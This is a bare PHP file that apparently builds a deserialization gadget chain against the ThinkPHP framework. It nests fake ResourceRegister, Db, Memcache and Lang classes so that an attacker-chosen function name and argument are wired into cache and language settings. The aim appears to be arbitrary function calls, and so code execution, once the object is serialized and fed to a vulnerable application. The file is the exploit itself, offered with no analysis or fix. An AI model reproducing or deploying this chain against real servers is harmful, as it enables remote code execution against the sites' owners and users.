<?php

namespace think\route
{
    class ResourceRegister
    {
        protected $resource;
        protected $registered = false;

        public function __construct($function, $parameter)
        {
            $this->resource = new \think\Db($function, $parameter);
        }
    }
}

namespace think
{
    class Db
    {
        protected $config;
        protected $instance = [];

        public function __construct($function, $parameter)
        {
            $this->config = new \think\cache\driver\Memcache($function, $parameter);
        }
    }

    class Lang
    {
        protected $config = ['allow_group' => false];
        private $lang;
        private $range = 'x';

        public function __construct($parameter)
        {
            $this->lang = ['x' => ['database.default' => $parameter]];
        }
    }
}

namespace think\cache\driver
{
    class Memcache
    {
        protected $handler;
        protected $options;

        public function __construct($function, $parameter)
        {
            $this->handler = new \think\Lang($parameter);
            $this->options = ['prefix' => '', 'serialize' => [1 => $function]];
        }
    }
}
